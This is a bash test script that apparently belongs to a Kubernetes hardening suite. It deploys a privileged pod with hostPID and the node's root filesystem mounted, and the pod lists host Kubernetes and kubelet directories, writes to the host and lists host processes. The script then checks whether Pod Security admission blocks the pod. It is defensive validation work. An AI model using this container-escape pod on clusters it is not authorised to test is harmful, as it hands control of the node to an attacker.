#!/usr/bin/env bash
# Attack 02: deploy a privileged pod that mounts the node filesystem (T1610 deploy container, T1611 escape to host).
# The attacker is anyone who may create pods in the namespace (a stolen deploy credential, a CI token).
# Baseline: Pod Security level "privileged" lets the pod in, and the pod then owns the node.
# Hardened: Pod Security "restricted" refuses the pod at admission, before anything is stored or started.
set -euo pipefail
# shellcheck source=lib.sh
source "$(dirname "${BASH_SOURCE[0]}")/lib.sh"
attack_init 02 privileged-hostpath

POD=kubeshield-attack-02
IMAGE="${IMAGE_BACKEND}"   # a pinned image the nodes already hold; busybox tools (ls, ps, chroot) are all we need
EVIDENCE_DIR="${RESULTS_DIR}/evidence"

cleanup() {
  kubectl -n "${NAMESPACE}" delete pod "${POD}" --ignore-not-found --wait=true >/dev/null
}
ATTACK_CLEANUP=cleanup
cleanup   # a leftover from an interrupted run would make "apply" a no-op on a stale pod

# What the pod does once it runs. The quoted heredoc keeps $(...) for the shell inside the pod.
#   - read the NODE's hostname through the mount; a container's own hostname is its pod name, so a match
#     with spec.nodeName (checked below) proves the host filesystem was read
#   - list sensitive host directories (names only, no file contents)
#   - write and remove a marker file on the host (write access, not just read)
#   - list host processes (hostPID shares the node's process table)
read -r -d '' SCRIPT <<'EOS' || true
echo "KUBESHIELD_HOSTNAME=$(cat /host/etc/hostname)"
echo "--- host: ls /host/etc/kubernetes"; ls -la /host/etc/kubernetes
echo "--- host: ls /host/var/lib/kubelet"; ls /host/var/lib/kubelet
echo "--- host: write and remove a marker file"
echo owned > /host/tmp/kubeshield-attack-02 && cat /host/tmp/kubeshield-attack-02 && rm /host/tmp/kubeshield-attack-02
echo "--- host: processes (first 15)"; ps -o pid,user,args | head -15
EOS

# Indent every line of the script to sit under "args: - |" in the manifest below.
INDENT="          "
SCRIPT_INDENTED="${INDENT}${SCRIPT//$'\n'/$'\n'${INDENT}}"

# The attempt, as admin. A Pod made from this manifest asks for everything Pod Security forbids.
rc=0
out="$(kubectl apply -f - 2>&1 <<EOF
apiVersion: v1
kind: Pod
metadata:
  name: ${POD}
  namespace: ${NAMESPACE}
  labels: {app: kubeshield-attack}
spec:
  restartPolicy: Never
  hostPID: true            # sees and signals every process on the node
  containers:
    - name: attacker
      image: ${IMAGE}
      command: ["sh", "-c"]
      args:
        - |
${SCRIPT_INDENTED}
      securityContext:
        privileged: true   # all capabilities, no seccomp, access to every device
      volumeMounts:
        - {name: host-root, mountPath: /host}
  volumes:
    - name: host-root
      hostPath: {path: /}  # the node's whole root filesystem
EOF
)" || rc=$?

GOAL='KUBESHIELD_HOSTNAME='
# The denial must come from Pod Security, so a typo or an RBAC error cannot pass for a block.
BLOCK='violates PodSecurity "restricted:'

if [[ "${rc}" -eq 0 ]]; then
  # Created. Wait for the pod to run to the end, then judge by what it printed, not by "created".
  if kubectl -n "${NAMESPACE}" wait --for=jsonpath='{.status.phase}'=Succeeded "pod/${POD}" --timeout=120s >/dev/null 2>&1; then
    out="$(kubectl -n "${NAMESPACE}" logs "${POD}" 2>&1)" || out="could not read logs: ${out}"
    node="$(kubectl -n "${NAMESPACE}" get pod "${POD}" -o jsonpath='{.spec.nodeName}')"
    seen="$(sed -n 's/^KUBESHIELD_HOSTNAME=//p' <<<"${out}")"
    if [[ -n "${node}" && "${seen}" != "${node}" ]]; then
      out="hostname read through the mount (${seen}) is not the node name (${node}); not proof of host access"
    else
      mkdir -p "${EVIDENCE_DIR}"
      {
        echo "# Attack 02 evidence, state=${ATTACK_STATE}, node=${node}"
        echo "# Everything below was produced by a pod created in namespace ${NAMESPACE} with privileged=true, hostPID=true and hostPath /"
        echo "${out}"
      } >"${EVIDENCE_DIR}/02-host-access-${ATTACK_STATE}.txt"
    fi
  else
    out="pod was created but did not finish: $(kubectl -n "${NAMESPACE}" get pod "${POD}" 2>&1 | tail -1)"
  fi
fi

classify "${rc}" "${out}" "${GOAL}" "${BLOCK}"
if [[ "${VERDICT}" == ALLOWED ]]; then
  EVIDENCE="goal reached: pod read the node's own hostname (${node}) through hostPath /, listed host files and processes, wrote to the host (evidence: results/evidence/02-host-access-${ATTACK_STATE}.txt)"
fi
finish
